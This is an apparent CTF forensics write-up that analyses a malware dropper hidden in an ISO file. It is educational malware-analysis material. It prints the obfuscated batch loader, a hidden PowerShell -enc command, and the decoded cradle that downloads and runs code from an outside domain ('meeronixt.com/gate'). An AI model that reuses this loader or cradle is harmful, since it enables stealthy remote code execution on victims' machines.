# Transformers #2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44AFA8A00C553474`
> Repository: HeroCTF/HeroCTF_v6
> Original path: Forensics/Transformers_2/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Forensics/Transformers_2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** HeroCTF V 6
**Difficulty:** 

## Description

Can you identify to wich malware dropper the iso file is related ? Beside, it looks like the dropper is contacting a remote ressources, can you extract the domain name the dropper tries to reach ? TLP:GREEN/PAP:AMBER Format : <REDACTED_FLAG> Example : <REDACTED_FLAG>

## Concept

Can you identify to wich malware dropper the iso file is related ? Beside, it looks like the dropper is contacting a remote ressources, can you extract the domain name the dropper tries to reach ? TLP:GREEN/PAP:AMBER Format : <REDACTED_FLAG> Example : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Transformers #2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve
- Solve (command 2)
- Solve (command 3)

## Tools

strings, file

## Phases

### exploitation: Solve

To find the name of the famous dropper,you can search by: the name of the file ( bad idea but it's a CTF so soon or later someone would have push the file with the name I gave on any sandbox/virustotal ) the hash of the .iso, or the .lnk (recommended way ) ​ on google First page name in the link Search the hash in malware sample public database like malware bazaar https://bazaar.abuse.ch/browse.php?search=sha256%3Ab824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860 Dropper name => B

```bash
strings monthly-report-S3-2024.iso
[some garbage]
...
@echo off
:drzclsxvupw
set nqudlc=q
:jgvinpsutyw
set fiezbj=a
:rxqbgdzfitm
set msonvq=y
:nrsowealbgt
set dhltmr=u
:kmrdcueqphz
set sgcuek=m
:oxwnaylmrbe
set vzbtmg=z
:zkcdvpsuyla
set fysdib=o
:xfhmgkeciqd
set wvopta=j
:nzywfxjsarm
set skuweh=s
:udpthcvznyf
set dayvow=r
:ksxpbguolhi
set qtlekd=w
:ezkafqrjmsg
set ynwiok=f
:tlubafkrcjq
set fblvmd=b
:miydogxwuze
set nryihu=p
:shbclnfxmug
set msotjd=v
:vrkdhtwycse
set beicuz=d
:mlriuxhvktd
set vmefxs=e
:gwflzjxyrke
set yplurb=c
:iaqcolgbmjx
set koxzju=n
:uwfesitardk
set ncbdqi=t
:yoclxjvthns
set wkcnoz=i
:bmuzlkxjgdo
set qawudo=l
:cihavwbtjxs
set tbilrv=h
:dkyqpfrguew
set wgtpdy=k
:jdoxmbsckre
set uhafms=x
:itjnoalbxfs
set ojuvcf=g
:hmdvrkgajxo
:X%yplurb%M%fblvmd%RDHB%nryihu%Z%beicuz%%nryihu%UW%qtlekd%WVA%msonvq%%wvopta%%tbilrv%I
%nryihu%%fysdib%%qtlekd%%vmefxs%%dayvow%%skuweh%%tbilrv%%vmefxs%%qawudo%%qawudo% -%qtlekd% %tbilrv%%wkcnoz%%beicuz%%beicuz%%vmefxs%%koxzju% -%koxzju%%fysdib%%nryihu% -%vmefxs%%nryihu% %fblvmd%%msonvq%%nryihu%%fiezbj%%skuweh%%skuweh% -%vmefxs%%koxzju%%yplurb% SQBFAF%ojuvcf%AIAA%fysdib%AE4AZQB3AC0AT%qtlekd%B%wkcnoz%AG%fysdib%AZQB%wvopta%AHQAIABOAGUA%beicuz%AA%dhltmr%AF%yplurb%AZQB%wkcnoz%AGMA%fblvmd%AB%nryihu%AGUA%fblvmd%%ojuvcf%B0AC%wgtpdy%AL%ojuvcf%B%wgtpdy%AG8A%beicuz%%qtlekd%B%dhltmr%AG%qtlekd%A%fblvmd%%qtlekd%B%tbilrv%AGQA%yplurb%%qtlekd%B0AHIA%fiezbj%QB%dhltmr%AG%yplurb%AKAA%wkcnoz%AG%ojuvcf%A%beicuz%AB0AHAAO%ojuvcf%A%msotjd%AC8A%fblvmd%QB%qawudo%AGUA%yplurb%%ojuvcf%B%msotjd%AG4A%fiezbj%QB4AHQAL%ojuvcf%B%wvopta%AG8A%fblvmd%QA%msotjd%AG%yplurb%AYQB0AGUAI%ojuvcf%A%nryihu%AA==
:EC%nryihu%%vzbtmg%%dhltmr%B%fysdib%V
...
```

**Expected:** $ sha256sum monthly-report-S3-2024.iso 
b824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860  monthly-report-S3-2024.iso

### exploitation: Solve (command 2)

To find the name of the famous dropper,you can search by: the name of the file ( bad idea but it's a CTF so soon or later someone would have push the file with the name I gave on any sandbox/virustotal ) the hash of the .iso, or the .lnk (recommended way ) ​ on google First page name in the link Search the hash in malware sample public database like malware bazaar https://bazaar.abuse.ch/browse.php?search=sha256%3Ab824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860 Dropper name => B

Documented artifact:
powershell -w hidden -nop -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AbQBlAGUAcgBvAG4AaQB4AHQALgBjAG8AbQAvAGcAYQB0AGUAIgApAA==

**Expected:** $ sha256sum monthly-report-S3-2024.iso 
b824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860  monthly-report-S3-2024.iso

### exploitation: Solve (command 3)

To find the name of the famous dropper,you can search by: the name of the file ( bad idea but it's a CTF so soon or later someone would have push the file with the name I gave on any sandbox/virustotal ) the hash of the .iso, or the .lnk (recommended way ) ​ on google First page name in the link Search the hash in malware sample public database like malware bazaar https://bazaar.abuse.ch/browse.php?search=sha256%3Ab824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860 Dropper name => B

```bash
echo -n "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AbQBlAGUAcgBvAG4AaQB4AHQALgBjAG8AbQAvAGcAYQB0AGUAIgApAA==" | base64 -d
IEX (New-Object Net.Webclient).downloadstring("http://meeronixt.com/gate")
```

**Expected:** $ sha256sum monthly-report-S3-2024.iso 
b824715290b48f5eaea19954e7d8825110dd6bfc99158154a4b1452ce1b3b860  monthly-report-S3-2024.iso

## Source

- Repository: `HeroCTF/HeroCTF_v6`
- Path: `Forensics/Transformers_2/README.md`
- Commit: `2908eb81a8677da569a6a6b0007de8afcda3de20`
- URL: https://github.com/HeroCTF/HeroCTF_v6/blob/2908eb81a8677da569a6a6b0007de8afcda3de20/Forensics/Transformers_2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
